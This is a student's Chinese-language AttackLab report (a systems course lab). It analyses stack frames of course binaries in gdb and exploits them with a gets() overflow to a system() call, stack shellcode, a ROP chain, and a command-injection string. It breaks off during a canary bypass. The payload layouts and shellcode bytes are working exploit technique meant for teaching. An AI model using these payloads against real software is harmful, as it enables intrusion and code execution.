# Lab 3 AttackLab 实验报告

> 仓库地址：`https://github.com/chenrun0219/ics-2026-attacklab.git`

---

## 实验环境

| Item | 软件/版本 |
| --- | --- |
| 操作系统 | Ubuntu 24.04 |
| 调试器 | gdb 15.1 + GEF 插件 |
| 分析工具 | `objdump`等  |
> 实验前准备：安装 GEF `https://hugsy.github.io/gef/`

## 1. 任务：观察栈帧 `input`（20 pts）

### 1.1 断点与运行

```bash
cd attack
gdb -q ./dark-calc
# ....
gef➤  b input
gef➤  r
```
![1.1](images/1.png)

### 1.2 问题 1：`input` 函数是谁调用的？

**答：`main` 调用了 `input`。**

`trace`（或 `bt`）部分输出：

```
#0  0x000000000040197b in input ()
#1  0x0000000000401ad1 in main ()
```

`main` 的汇编中调用点是 `0x401acc: e8 a6 fe ff ff  call 401977 <input>`，
返回地址 `0x401ad1` 正好是 `main+0xe`（`call` 的下一条指令 `mov eax,0x0`）。

> 补充：`main` 本身也不是被 `_start` 直接调用的——链接时使用了
> `-Wl,--wrap=main`，真正的调用链是 `_start → __libc_start_main → __wrap_main → main → input`。
> 所以 `[$rbp+0x18]` 处的 `0x401c1f` 是 `__wrap_main` 中 `call main` 的返回地址。

![截图 1-2：GEF 的 trace / bt 部分](images/t1-2.png)

> **截图指南 1-2**：在上面基础上执行 `bt`，截图包含完整调用栈（`#0 input`、`#1 main` 两帧即可）。

### 1.3 问题 2：`input` 的前三条指令在做什么？`$rbp` 指向的值来自哪里？

`code:x86:64` 部分（`input` 开头）：

```asm
0x401977 <input+0>  push rbp
0x401978 <input+1>  mov  rbp, rsp
0x40197b <input+4>  sub  rsp, 0x10
```

这三条就是函数的 **prologue**：

1. `push rbp`：把调用者（`main`）当前使用的帧基址 `0x721000800ff0` 压到栈上，
   位置正好是 `$rsp-8`，压完 `$rsp = 0x721000800fe0`；
2. `mov rbp, rsp`：让 `rbp` 指向这个刚保存下来的槽位，从此 `rbp` 成为**本函数栈帧的基准**，
   局部变量都写成 `[rbp-0x10]` 这种「相对于 `rbp` 的负偏移」；
3. `sub rsp, 0x10`：把 `rsp` 向下挪 16 字节，为 `char expression[16]` 腾出空间
   （同时让 `rsp` 保持 16 字节对齐）。

此时 **`$rbp = 0x721000800fe0`，它指向的内存里存的是 `0x721000800ff0`**。

这个值的**来源**是 `main` 的 prologue：`main` 执行 `0x401ac3: push rbp` 保存了它自己的调用者的
`rbp`，然后 `0x401ac4: mov rbp,rsp` 把 `rbp` 设为当时的 `rsp`。而 `main` 进入时的 `rsp` 是
`__wrap_main` 设置的：

```asm
0x401c0e <__wrap_main>  push r12
0x401c10                mov  r12, rsp
0x401c13                mov  rsp, QWORD PTR [fixed_stack_top]   # = 0x721000801000
0x401c1a                call 401ac3 <main>                     # 压入 0x401c1f，rsp = 0x...0ff8
```

于是 `main` 的 `push rbp` 把旧 `rbp` 写在 `0x721000800ff0`，`mov rbp,rsp` 让
`main` 的 `$rbp = 0x721000800ff0`。也就是说：

> `[$rbp] = 0x721000800ff0` 是 **`main` 的帧基址**，由 `main` 的 prologue
> （`push rbp` 保存旧值 + `mov rbp,rsp` 建立新帧）产生，最终来自 `__wrap_main` 设置的
> `rsp = fixed_stack_top`。

### 1.4 问题 3：调用栈上 `$rbp + 8` 处存的是什么？

**答：是 `0x401ad1`，即 `main` 中 `call input` 的下一条指令地址，也就是 `input` 的返回地址。**

用 `disas main` 可以看到：

```asm
0x401ac3 <main+0>   push rbp
0x401ac4 <main+1>   mov  rbp, rsp
0x401ac7 <main+4>   mov  eax, 0x0
0x401acc <main+9>   call 401977 <input>     # ← 这里调用
0x401ad1 <main+14>  mov  eax, 0x0           # ← $rbp+8 里存的就是这个地址
0x401ad6 <main+19>  call 4019d7 <eval>
0x401adb <main+24>  jmp  401ac7 <main+4>
```

`input` 的 `$rbp+8` 与 `main` 调用前的 `$rsp` 是同一个地址 `0x721000800fe8`。

验证命令：

```
gef➤  x/2gx $rbp
0x721000800fe0: 0x0000721000800ff0  0x0000000000401ad1
gef➤  x/i 0x401ad1
   0x401ad1 <main+14>:  mov    eax,0x0
```

![截图 1-3：disas main 与 x/2gx $rbp](images/t1-3.png)

> **截图指南 1-3**：在 `input` 断点处执行 `disas main` 和 `x/2gx $rbp`（或看 GEF 的 `stack` 块），截图需同时包含 `call input` 那一行和 `x/2gx` 的结果。

### 1.5 问题 4：是哪一行汇编把值写进了 `$rbp + 8`？

**答：是 `main` 里的 `0x401acc: call 401977 <input>`（机器码 `e8 a6 fe ff ff`）。**

`call` 指令的语义是「`rsp -= 8`；把下一条指令的地址写入 `[rsp]`；`rip = 目标地址`」。
它压入的正是 `0x401ad1`，而压入之后的 `rsp = 0x721000800fe8`，恰好就是 `input` 的 `$rbp + 8`。

逐指令验证：

```
gef➤  b *0x401acc
gef➤  r
gef➤  info registers rsp rbp
rsp   0x0000721000800ff0       # call 之前
rbp   0x0000721000800ff0
gef➤  si                       # 执行 call，进入 input
gef➤  info registers rsp rip
rsp   0x0000721000800fe8       # call 压栈之后
rip   0x0000000000401977 <input>
gef➤  x/gx $rsp
0x721000800fe8: 0x0000000000401ad1     # 这就是返回地址
```

![截图 1-4：在 0x401acc 单步 si 前后 rsp 与 [rsp] 的变化](images/t1-4.png)

> **截图指南 1-4**：在 `input` 断点处 `b *0x401acc`、`r`（会先停在 `main` 的 `call` 处），先 `info registers rsp` 并 `x/gx $rsp`，再 `si` 一次，重复上述命令。截图要能对比「si 前 rsp=0x...0ff0」「si 后 rsp=0x...0fe8 且 [rsp]=0x401ad1」。

### 1.6 问题 5：逐指令观察 `leave` / `ret`，总结 `call`、prologue、`leave`、`ret` 的作用

先在 `input` 的 `leave` 之前（`0x4019d5`）下断点：

```
gef➤  b *0x4019d5
gef➤  c
```

| 步骤 | 指令 | `$rsp` | `$rbp` | 内存变化 |
| --- | --- | --- | --- | --- |
| `leave` 之前 | — | `0x721000800fd0` | `0x721000800fe0` | 栈帧仍占用 `0x...fd0 ~ 0x...fdf` |
| 执行 `leave` 的第一半 `mov rsp,rbp` | `0x4019d5` | `0x721000800fe0` | `0x721000800fe0` | 局部变量空间被「丢弃」（`rsp` 上移） |
| 执行 `pop rbp` | `0x4019d6` | `0x721000800fe8` | `0x721000800ff0` | `rbp` 恢复成 `main` 的帧基址 |
| 执行 `ret` | `0x4019d6` | `0x721000800ff0` | `0x721000800ff0` | `rip = 0x401ad1`，回到 `main+0xe` |

四条机制的作用总结：

| 机制 | 指令 | 作用 |
| --- | --- | --- |
| `call` | `call target` | 把返回地址（`call` 的下一条指令）压栈，然后跳转到目标；**同时完成「控制流转移」和「留下返回点」** |
| prologue | `push rbp; mov rbp,rsp; sub rsp,N` | 保存调用者的帧基址、建立**本帧的基准 `rbp`**、为局部变量分配 `N` 字节 |
| `leave` | `mov rsp,rbp; pop rbp` | 等价于 `rsp = rbp` 后弹栈：**一次性回收整个栈帧**，并恢复调用者的 `rbp` |
| `ret` | `ret` | 从 `[rsp]` 弹出返回地址写入 `rip`，`rsp += 8`，**把控制权交还调用者** |

一句话：**栈帧的分配/回收完全靠 `rsp` 的加减，而 `rbp` 提供了一个「本帧内偏移不变」的基准**。
正是因为 `rbp` 相对偏移固定，函数返回时只要 `rsp = rbp; pop rbp; ret` 就能干净地回到调用者——
这也正是后面所有攻击的入口：**只要能改写 `[rbp+8]`，就能改写 `ret` 的去向。**

![截图 1-5：leave 之前 / ret 之后寄存器的变化](images/t1-5.png)

> **截图指南 1-5**：在 `0x4019d5` 断点处截图（含 `registers` 与 `stack` 两块），然后连续 `si` 三次，再截一张。两张图对照即可看出 `rsp`、`rbp` 与 `stack` 的变化。

---

## 2. 任务：用不同长度的字符串输入测试 `dark-calc`（5 pts）

### 2.1 输入 20 个 ASCII 字符

20 个字符 + `gets()` 自动追加的 `\0`，共写入 21 字节，即 16 字节缓冲区 + **5 字节越过边界**。

```bash
cd attack
python3 -c "import sys; sys.stdout.write('A'*20+'\n')" | ./dark-calc
```

实际输出：

```
Enter an expression (length up to 15):
Executing: echo $((AAAAAAAAAAAAAAA))
0
Enter an expression (length up to 15):
42_is_The_Ànswer
```

**程序没有崩溃**。原因有两点：

1. `eval()` 里 `len` 被截断为 `MAXLEN = 15`，所以 `command_buf` 里只有 15 个 `A`，
   `system()` 依旧执行成功（打印 `0`）；
2. 被破坏的只有 **saved rbp**，而 `main` 的循环体（`mov eax,0; call input; call eval; jmp`）
   **完全不使用 `rbp`**，所以这个「脏 `rbp`」暂时无害。

### 2.2 输入 32 个 ASCII 字符

32 个字符 + `\0` = 33 字节 = 16 字节缓冲区 + 8 字节 saved rbp + **9 字节覆盖返回地址**。

```bash
python3 -c "import sys; sys.stdout.write('A'*32+'\n')" | ./dark-calc
```

实际输出：

```
Enter an expression (length up to 15):
段错误 (核心已转储)
```

程序在 `input` 返回时崩溃。GDB 中 `0x4019d6`（`ret`）处收到 `SIGSEGV`：

```
Program received signal SIGSEGV, Segmentation fault.
0x00000000004019d6 in input ()
rip   0x00000000004019d6 <input+95>
rbp   0x4141414141414141
```

因为 `ret` 从栈上弹出的「返回地址」已经变成 `0x4141414141414141`，CPU 尝试从该地址取指令失败。

### 2.3 在 `gets` 返回后用 GDB 观察栈帧

断点下在 `gets@plt` 调用之后（`0x40199f`）：

```
gef➤  b *0x40199f
gef➤  r
gef➤  x/6gx $rbp-0x10
```

**20 字符时：**

```
0x721000800fd0: 0x4141414141414141  0x4141414141414141   # expression[16] 全是 A
0x721000800fe0: 0x0000720041414141  0x0000000000401ad1   # saved rbp 被改写 / 返回地址完好
0x721000800ff0: 0x00007fffffffdc60  0x0000000000401c1f
```

**32 字符时：**

```
0x721000800fd0: 0x4141414141414141  0x4141414141414141
0x721000800fe0: 0x4141414141414141  0x4141414141414141   # saved rbp 与返回地址都成了 0x4141...
0x721000800ff0: 0x00007fffffffdc00  0x0000000000401c1f
```

**结论：超量的数据被写到了缓冲区「高地址方向」上紧邻的栈数据里**，
顺序是：`expression` → `saved rbp` → **返回地址** → `main` 的栈帧。

> 补充实验（崩溃点的区别）：
>
> | 输入字符数 | 实际写入字节 | 崩溃位置 |
> | --- | --- | --- |
> | 20 | 21 | 不崩溃 |
> | 32 | 33 | `input` 的 `ret`（`0x4019d6`），`rip` 跳到 `0x4141414141414141` |
> | 40 | 41 | 同上，仍然是 `ret` 处崩溃 |
> | **48** | 49 | **`gets()` 内部**（libc `_IO_gets+83: movb $0x0,(%rdx)`），即写终止符时踩到守护页 |
>
> 因为这块栈区域的上方 `0x721000801000` 是 `mprotect(PROT_NONE)` 出来的守护页（`---p`），
> 一旦写到那里硬件就会拦截——这正是「页表权限」在起作用。
> 本实验里缓冲区上方**总共只有 `0x30 = 48` 字节**可用（还要留 1 字节给 `'\0'`）。

![截图 2-1：20 个字符的运行结果](images/t2-1.png)

> **截图指南 2-1**：在 `attack/` 下执行 `python3 -c "import sys; sys.stdout.write('A'*20+'\n')" | ./dark-calc`，截取完整终端输出（可见 `Executing: echo $((AAAAAAAAAAAAAAA))` 与 `0`，且无报错）。

![截图 2-2：32 个字符的运行结果](images/t2-2.png)

> **截图指南 2-2**：同样的命令把 `20` 改成 `32`，截图应包含 `段错误 (核心已转储)`。

![截图 2-3：两种长度下 x/6gx $rbp-0x10 的对比](images/t2-3.png)

> **截图指南 2-3**：在 `0x40199f` 断点处分别用两个输入文件 `run < /tmp/p20`、`run < /tmp/p32`（先 `python3 -c ... > /tmp/p20` 生成），各执行一次 `x/6gx $rbp-0x10` 并截图。

---

## 3. 任务：利用缓冲区漏洞执行 `./malware`（25 + 5 pts）

### 3.1 攻击思路

1. `input()` 的缓冲区只有 16 字节，但 `gets()` 不做任何长度检查；栈帧固定为
   `expression[16] | saved rbp | 返回地址`，所以 **第 25~32 字节就是返回地址**。
2. 我们的目标不是「跳到 `malware`」——`malware` 是一个 shell 脚本，不是可执行函数。
   正确的做法是**劫持控制流，让程序自己去执行 shell 命令**。
3. 关键有利条件：`input()` 里的 `strcpy(command_buf, expression)` 同样是**无界拷贝**，
   在 `leave; ret` 之前，它已经把整段 payload（含填充与地址字节）原样写进了全局
   `command_buf`（`0x6030d0`）。
4. `eval()` 中有一段很合适的代码：

   ```asm
   0x401a6b <eval+148>  mov  edi, 0x6030d0     # edi = command_buf
   0x401a70 <eval+153>  call 4017e0 <system@plt>
   ```

   只要把返回地址改成 `0x401a6b`，程序就会**跳过 `echo $((...))` 的拼接**，
   直接 `system(command_buf)`。
5. `command_buf` 的内容以 `./malware;#` 开头。`#` 是 shell 的注释符号，
   于是跟在后面的一切（`A` 填充、地址字节里的非打印字符）都会被 shell 忽略。

### 3.2 payload 结构（`payload.py`）

| 偏移 | 长度 | 内容 | 作用 |
| --- | --- | --- | --- |
| `0x00` | 11 | `./malware;#` | 真正要被执行的命令（`#` 之后全是注释） |
| `0x0b` | 5 | `AAAAA` | 填满 16 字节的 `expression[16]` |
| `0x10` | 8 | `BBBBBBBB` | 覆盖 saved `rbp`（随便填） |
| `0x18` | 8 | `6b 1a 40 00 00 00 00 00` → `0x401a6b` | **新的返回地址**：`mov edi,command_buf; call system` |

最终 payload 长度 32 字节（+1 个由 `gets()` 追加的 `\0`）。
注意地址中不含 `0x0a`，否则 `gets()` 会提前结束读取。

### 3.3 验证

```bash
cd attack
python3 ../payload.py | ./dark-calc
```

输出（截取关键部分）：

```
Enter an expression (length up to 15):

systemd,1 splash
  └─...
      └─bash,3908 ...
          └─dark-calc,4217
              └─sh,4218 -c -- ./malware;#AAAAABBBBBBBBk\032@
                  └─malware,4219 ./malware
                      └─pstree,4220 ...

### The bomb was triggered by the dark-calc process. ###
### You have successfully detonated the bomb! Congratulations! ###
```

`pstree` 清楚地显示 `malware` 的祖先进程里有 `dark-calc`，因此判定「炸弹由 `dark-calc` 触发」。

**关于退出状态**：`system()` 返回后，`eval` 还会执行它的 epilogue `leave`，
而此时 `rbp` 已被我们写成 `0x4242424242424242`，于是进程在 `leave` 处收到 `SIGBUS/SIGSEGV`。
这不影响判定（目标字符串在崩溃前已经打印并被 `fflush` 刷出，评测脚本也只检查 stdout 内容）。

### 3.4 另一个（不需要溢出的）思路

题目提示「似乎还有不利用栈溢出漏洞解决的办法」。答案是：`eval()` 把用户输入
直接拼进 `system()` 的命令串，本身就是命令注入：

```
Enter an expression (length up to 15):
1));./malware;#
Executing: echo $((1));./malware;#))
```

`command_buf` 被拼成 `echo $((1));./malware;#))`，shell 先 `echo $((1))`，再执行
`./malware`，`#))` 被注释掉。**但本题要求必须走栈溢出路径**，因此提交的
`payload.py` 采用的是 3.1~3.3 的方案。

![截图 3-1：payload.py 内容与生成结果](images/t3-1.png)

> **截图指南 3-1**：`cat ../payload.py`（或直接截编辑器），再执行 `python3 ../payload.py | xxd | head`，展示 32 字节 payload 的十六进制内容（能看到 `2e 2f 6d 61 6c 77 61 72 65 3b 23` 与末尾的 `6b 1a 40 00`）。

![截图 3-2：malware 被成功触发](images/t3-2.png)

> **截图指南 3-2**：执行 `cd attack && python3 ../payload.py | ./dark-calc`，截图需包含 `### You have successfully detonated the bomb! Congratulations! ###` 以及 `pstree` 中的 `dark-calc → sh -c -- ./malware → malware` 三层关系。

![截图 3-3（可选）：GDB 中确认返回地址被改写](images/t3-3.png)

> **截图指南 3-3**：`python3 ../payload.py > /tmp/p1`，在 GDB 中 `b *0x4019d5`（`leave` 前）后 `run < /tmp/p1`，执行 `x/4gx $rbp-0x10`，可以看到 `0x721000800fe8` 处的值变成了 `0x401a6b`。

---

## 4. 任务：用 GDB 检查 `main` 函数的机器码（5 pts）

### 4.1 方法

```
gef➤  b input
gef➤  r
gef➤  disas main
gef➤  x/16xb 0x401ac3
```

### 4.2 前三行汇编对应的机器码

| 地址 | 机器码 | 字节数 | 汇编 |
| --- | --- | --- | --- |
| `0x401ac3` | `55` | 1 | `push rbp` |
| `0x401ac4` | `48 89 e5` | 3 | `mov rbp, rsp` |
| `0x401ac7` | `b8 00 00 00 00` | 5 | `mov eax, 0x0` |
| `0x401acc` | `e8 a6 fe ff ff` | 5 | `call 401977 <input>` |

`x/16xb 0x401ac3` 的实际输出（GDB 每行打印 8 个字节）：

```
0x401ac3 <main>:    0x55  0x48  0x89  0xe5  0xb8  0x00  0x00  0x00
0x401acb <main+8>:  0x00  0xe8  0xa6  0xfe  0xff  0xff  0xb8  0x00
```

把两行拼起来看：`55 | 48 89 e5 | b8 00 00 00 00 | e8 a6 fe ff ff | b8 ...`，
正好是「1 字节 → 3 字节 → 5 字节 → 5 字节」的四条指令。

### 4.3 内存中的排列方式

```
低地址 ─────────────────────────────────────────────────────────► 高地址
0x401ac3   0x401ac4        0x401ac7                    0x401acc
┌────┐   ┌───────────┐   ┌────────────────────┐   ┌─────────────────┐
│ 55 │   │ 48  89  e5│   │ b8  00  00  00  00 │   │ e8 a6 fe ff ff  │
└────┘   └───────────┘   └────────────────────┘   └─────────────────┘
push rbp  mov rbp,rsp      mov eax, 0            call input
 1 字节      3 字节              5 字节                 5 字节
0x401ac3  0x401ac4~0x401ac6  0x401ac7~0x401acb     0x401acc~0x401ad0
```

要点：

- 机器码在内存中**严格按地址从低到高依次排列**，指令之间没有分隔符，长度由指令本身决定；
- 多字节立即数/偏移按**小端序**存放，例如 `mov eax,0` 的操作码是 `b8`，后面紧跟 4 个 `00`；
- `call` 用的是 `rel32` 相对偏移：`e8` + `a6 fe ff ff`（= `-0x15a`），
  `0x401ad1 - 0x15a = 0x401977`，正好是 `input`；
- 因为指令长度可变，**判断边界只能靠逐条 `si` 观察 `rip`**：

  | 步骤 | `$rip` |
  | --- | --- |
  | 起始 | `0x401ac3` |
  | `si` 1 次 | `0x401ac4` |
  | `si` 2 次 | `0x401ac7` |
  | `si` 3 次 | `0x401acc` |

  每次 `rip` 的差值正好等于上一条指令的长度（1、3、5 字节）。

> 这一节的意义在于：机器码就是内存里的字节，只要能把控制流指到某个字节上，
> 甚至可以从一条指令的**中间**开始执行——这正是第 6 节 ROP 找 gadget 的理论依据。

![截图 4-1：disas main 的输出](images/t4-1.png)

> **截图指南 4-1**：在 GDB 中执行 `disas main`，截图包含前三行与 `call 401977 <input>`。

![截图 4-2：x/16xb 0x401ac3](images/t4-2.png)

> **截图指南 4-2**：执行 `x/16xb 0x401ac3`，与 4-1 的汇编逐条对照截图。

![截图 4-3：逐条 si 观察 rip](images/t4-3.png)

> **截图指南 4-3**：`b main` 后 `r`，连续执行 `si` 三次，每次 `info registers rip`；
> 建议把三次的结果拼在一张图里（或用 `display/i $pc` 让每次 `si` 自动显示当前指令）。

---

## 5. 任务：栈空间执行（25 + 5 pts）

### 5.1 为什么这里的栈既「可执行」又「地址固定」

`dark-calc` 在 `.init_array` 的第 2 项（`0x401add`）注册了一个构造函数
`init_fixed_stack()`，它在 `main` 之前执行：

```asm
0x401b0a  movabs rdi, 0x721000000000        # addr
0x401afd  mov    ecx, 0x100022              # MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED
0x401b02  mov    edx, 0x7                   # PROT_READ|PROT_WRITE|PROT_EXEC
0x401af7  mov    r8d, -1                    # fd = -1
0x401aed  mov    esi, 0x802000              # length
0x401b14  call   mmap@plt
...
0x401ba2  mprotect(base,          0x1000, PROT_NONE)   # 低端守护页
0x401bd1  mprotect(base + 0x801000, 0x1000, PROT_NONE) # 高端守护页
0x401c04  mov    [fixed_stack_top], base+0x801000
```

GDB 里的证据：

```
gef➤  info proc mappings
     0x721000000000  0x721000001000  ---p     # 低端守护页
     0x721000001000  0x721000801000  rwxp     # ← 我们的「调用栈」：可读可写可执行
     0x721000801000  0x721000802000  ---p     # 高端守护页
```

随后 `__wrap_main` 把 `rsp` 设为 `fixed_stack_top = 0x721000801000`，
于是**每次运行** `input` 的缓冲区都固定落在 `0x721000800fd0`。

### 5.2 帧布局与「只有 48 字节」的约束

| 地址 | 内容 | 由谁写 |
| --- | --- | --- |
| `0x721000800fd0` ~ `0x721000800fdf` | `expression[16]` | `gets()` |
| `0x721000800fe0` ~ `0x721000800fe7` | saved `rbp` | `gets()`（溢出时） |
| `0x721000800fe8` ~ `0x721000800fef` | **返回地址** | `gets()`（溢出时） |
| `0x721000800ff0` ~ `0x721000800fff` | `main` 的 saved rbp / 返回地址 | 可写 |
| `0x721000801000` | **守护页（PROT_NONE）** | 不可访问 |

缓冲区到守护页只有 `0x30 = 48` 字节，而 `gets()` 还要在末尾写一个 `'\0'`，
**所以 payload 最多 47 字节**——这正好呼应题目说的「留给我们写指令的空间更加少了」。

### 5.3 shellcode 设计

思路：在栈上写一小段机器码，让 `ret` 跳回缓冲区开头执行它；这段机器码调用
`grade_eval(4)`，然后**再跳回 `main`**，让程序自己走到 `exit(0)`（干净的退出路径）。

```asm
; ---- 第一部分：调用 grade_eval(4)，共 17 字节 ----
bf 04 00 00 00              mov  edi, 4              ; 第一个参数（rdi）
48 b8 87 1a 40 00 00 00 00 00
                            mov  rax, 0x401a87       ; grade_eval
ff d0                       call rax                 ; 「调用」它

; ---- 第二部分：跳过返回地址槽，回到 main，共 7 字节 ----
eb 0d                       jmp  +13                 ; 落到偏移 0x20 处
90 90 90 90 90              nop * 5                  ; 填充到偏移 0x18
<0x18..0x1f>                d0 0f 80 10 72 00 00 00  ; 0x721000800fd0（被 ret 消费）
; ---- 偏移 0x20 起 ----
50                          push rax                 ; 先把 rsp 再挪 8 字节（对齐）
68 c3 1a 40 00              push 0x401ac3            ; main
c3                          ret                      ; 跳到 main
```

三个设计细节：

1. **为什么用 `call rax` 而不是 `jmp rax`**：`call` 会把返回地址压栈，使得进入
   `grade_eval` 时 `rsp % 16 == 8`，满足 x86-64 SysV ABI 对「函数入口栈对齐」的要求，
   `grade_eval` 内部的 `call printf` 才不会踩到 `movaps` 的对齐异常。
2. **为什么最后还要 `push rax; push main; ret`**：`grade_eval` 的 `ret` 会把我们送回
   偏移 `0x11`（`call rax` 的下一条），那里是 `jmp +13`。此时 `rsp = 0x721000800ff0`，
   若直接用 `jmp main`，`main` 的入口对齐会差 8 字节，最终还是会在 `printf` 里崩。
   `push rax` 先把 `rsp` 调回 `...fe8`（≡ 8 mod 16），再 `push main; ret` 就等价于
   「以正确的对齐方式 call main」。
3. **为什么 payload 是 47 字节而不是 48**：`gets()` 会在末尾写 `'\0'`，
   48 字节的 payload 会让这个 `'\0'` 落在守护页上而触发 `SIGSEGV`。

### 5.4 payload 结构（`payload_dark.py`）

| 偏移 | 长度 | 内容 |
| --- | --- | --- |
| `0x00` | 17 | `mov edi,4; mov rax,0x401a87; call rax` |
| `0x11` | 7 | `eb 0d` + 5 个 `nop` |
| `0x18` | 8 | `0x721000800fd0`（**新的返回地址，指回缓冲区开头**） |
| `0x20` | 7 | `push rax; push 0x401ac3; ret` |
| `0x27` | 8 | `0x90` 填充，总长 47 字节 |

### 5.5 验证

```bash
cd attack
python3 ../payload_dark.py | ./dark-calc
```

```
Enter an expression (length up to 15):

 Hope A will be your grade!
Enter an expression (length up to 15):
42_is_The_Ànswer
```

程序输出包含 `Hope A will be your grade!`，并且**退出码为 0**（回到 `main` →
`input` 遇到 EOF → `puts(answer); exit(0)`），说明整条「栈上执行 → 回到主流程」的
跳板链是完整闭环的。

![截图 5-1：确认栈区域是 rwxp](images/t5-1.png)

> **截图指南 5-1**：GDB 中 `b input`、`r`，执行 `info proc mappings`（GEF 里是 `vmmap`），
> 截图需清楚显示 `0x721000001000  0x721000801000  rwxp` 这一段以及它上下两个 `---p` 守护页。

![截图 5-2：栈上执行的运行结果](images/t5-2.png)

> **截图指南 5-2**：执行 `cd attack && python3 ../payload_dark.py | ./dark-calc; echo "exit=$?"`，
> 截图要包含 ` Hope A will be your grade!` 与 `exit=0`。

![截图 5-3（可选）：GDB 中 rip 落到栈上](images/t5-3.png)

> **截图指南 5-3**：`python3 ../payload_dark.py > /tmp/p2`，GDB 中 `b *0x4019d5`、`run < /tmp/p2`，
> 再 `si` 两次（`leave`、`ret`），此时 `$rip` 应为 `0x721000800fd0`，截图 `registers` 与 `code` 两块。

---

## 6. 任务：ROP（10 + 10 pts）

### 6.1 前提条件

- `dark-calc-nx` 是 **non-PIE**：`.text` 永远从 `0x400000` 开始加载，指令地址可以硬编码；
- 栈**不可执行**（`GNU_STACK RW`）且**地址随机**（ASLR），所以既不能在栈上执行 shellcode，
  也没法硬编码栈地址；
- 结论：只能用程序**自己的代码片段（gadget）**拼出「把 `rdi` 设为 4，再调用 `grade_eval`」的效果。

### 6.2 找 gadget

题目提示 gadget 位于 `0x4019d0 ~ 0x401ae3`，也就是 `__libc_csu_init` 附近：

```asm
0x401a26  add  rsp, 0x8
0x401a2a  pop  rbx
0x401a2b  pop  rbp
0x401a2c  pop  r12
0x401a2e  pop  r13
0x401a30  pop  r14
0x401a32  pop  r15
0x401a34  ret
```

注意 `0x401a32` 的机器码是 `41 5f`，紧跟 `c3`。x86 指令长度可变，
**从 `0x401a33` 开始解码得到的是 `5f c3` = `pop rdi; ret`**：

```
0x401a33:  5f        pop rdi
0x401a34:  c3        ret
```

这正是题目提示「在 `0x4019d0` 到 `0x401ae3` 之间」的原因——它不是一条独立函数，
而是从 `pop r15` 的中间「错位」切出来的 gadget。

另外记录一个 `ret`（`0x4018c7`），仅用于需要微调栈对齐时使用。

用 Python 扫一遍可执行段里所有以 `c3` 结尾的 gadget（脚本见《实验指南》Step 6.1）
可以批量确认：

```
pop rdi ; ret                  2  0x401a33 0x401a79
ret                           14  0x401636 0x401731 ...
```

### 6.3 ROP 链布局

| 栈位置 | 内容 | 说明 |
| --- | --- | --- |
| `[rbp-0x10]` | `A` × 16 | 填满 `expression[16]` |
| `[rbp+0x00]` | `B` × 8 | 覆盖 saved rbp |
| `[rbp+0x08]` | `0x401a33` | **新的返回地址** → `pop rdi; ret` |
| `[rbp+0x10]` | `4` | `pop rdi` 取出它，于是 `rdi = 4` |
| `[rbp+0x18]` | `0x401978` | `ret` 跳进 `grade_eval` |
| `[rbp+0x20]` | `0x4019b4` | `grade_eval` 返回后回到 `main` |

执行流程：

```
input 的 ret
   └─► 0x401a33  pop rdi        (rdi = [rsp] = 4, rsp += 8)
                 ret            (rip = [rsp] = 0x401978, rsp += 8)
   └─► 0x401978  grade_eval(4)  → printf("\n\033[31m Hope %c ...", 'A')
                 leave; ret     (rip = [rsp] = 0x4019b4)
   └─► 0x4019b4  main           → input() → gets() 遇 EOF → puts(answer); exit(0)
```

### 6.4 栈对齐问题（题目提示 3）

x86-64 SysV ABI 规定：**函数入口处 `rsp + 8` 必须是 16 的倍数**，
也就是在 `call` 指令执行时 `rsp` 必须 16 字节对齐。`grade_eval` 内部的 `printf`
会在 SSE 路径上使用 `movaps`，一旦栈错位就会在 `printf` 里 `SIGSEGV`。

本机实测（`gdb -q ./dark-calc-nx` + `b *0x401978`）进入 `grade_eval` 时
`rsp % 16 == 8`，对齐正确，因此链可以原样使用。
若换一台机器 / 换一个 glibc 后崩溃在 `printf` 里，只需在链首插一个 `ret` gadget
（`0x4018c7`）把 `rsp` 再挪 8 字节即可——`payload_rop.py` 中保留了
`NEED_ALIGN_RET` 开关，改成 `True` 就能复现这种「补一个 ret」的写法。

### 6.5 验证

```bash
cd attack
python3 ../payload_rop.py | ./dark-calc-nx
```

```
Enter an expression (length up to 15):

 Hope A will be your grade!
Enter an expression (length up to 15):
42_is_The_Ànswer
```

退出码为 0。

![截图 6-1：在 csu 段中找到 pop rdi; ret](images/t6-1.png)

> **截图指南 6-1**：执行 `objdump -d -M intel dark-calc-nx | sed -n '/<__libc_csu_init>/,/^$/p'`，
> 截图包含 `401a32: 41 5f  pop r15` 与 `401a34: c3  ret` 两行，并在图上标注「从 0x401a33 进入 = 5f c3」。

![截图 6-2：ROP 链运行结果](images/t6-2.png)

> **截图指南 6-2**：`cd attack && python3 ../payload_rop.py | ./dark-calc-nx; echo "exit=$?"`，
> 截图包含 ` Hope A will be your grade!` 与 `exit=0`。

![截图 6-3（可选）：GDB 逐条观察 ROP 链](images/t6-3.png)

> **截图指南 6-3**：`python3 ../payload_rop.py > /tmp/p3`，GDB 中 `b *0x401a33`、`b *0x401978`、
> `run < /tmp/p3`，每停一次 `info registers rip rsp rdi` 并 `x/4gx $rsp`，展示「栈顶就是下一个 gadget 地址」的过程。

---

## 7. 任务：Canary（10 + 10 pts）

### 7.1 `dark-log` 的栈帧

源码中的结构体：

```c
struct log_frame {
  char expression[128];
  char logMsg[128];
  int  len;
  char pad[8];
};
```

`input()` 里 `sub rsp, 0x120`，反汇编给出的实际布局（相对于 `input` 的 `rbp`）：

| 偏移 | 内容 | 说明 |
| --- | --- | --- |
| `rbp-0x120` ~ `rbp-0x0a1` | `expression[128]` | `gets()` 的目标，**无长度检查** |
| `rbp-0x0a0` ~ `rbp-0x21` | `logMsg[128]` | `memcpy()` 的目标 |
| `rbp-0x020` ~ `rbp-0x01d` | `int len` | **紧跟在 `expression` 之后**（结构体顺序固定） |
| `rbp-0x01c` ~ `rbp-0x009` | `pad[8]` + 编译器填充 | |
| `rbp-0x008` | **canary**（`fs:0x28`） | 函数返回前校验 |
| `rbp+0x000` | saved `rbp` | |
| `rbp+0x008` | **返回地址** | |

如果直接用 `gets()` 一路写到返回地址，必然先写坏 canary，函数末尾的
`xor rax, [fs:0x28]; je ...; call __stack_chk_fail` 会让进程直接终止。

### 7.2 绕过思路：让程序自己「跨过」canary

`input()` 在 `gets()` 之后还有**第二次写**：

```c
memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));   // 固定拷贝 128 字节
```

两个关键点：

1. **`len` 可以被我们改写**。它就在 `expression` 之后 128 字节处，
   溢出 `expression` 就能把它设成任意值；
2. **目标地址由 `len` 决定**：`dest = logMsg + len = (rbp - 0xa0) + len`。

于是取

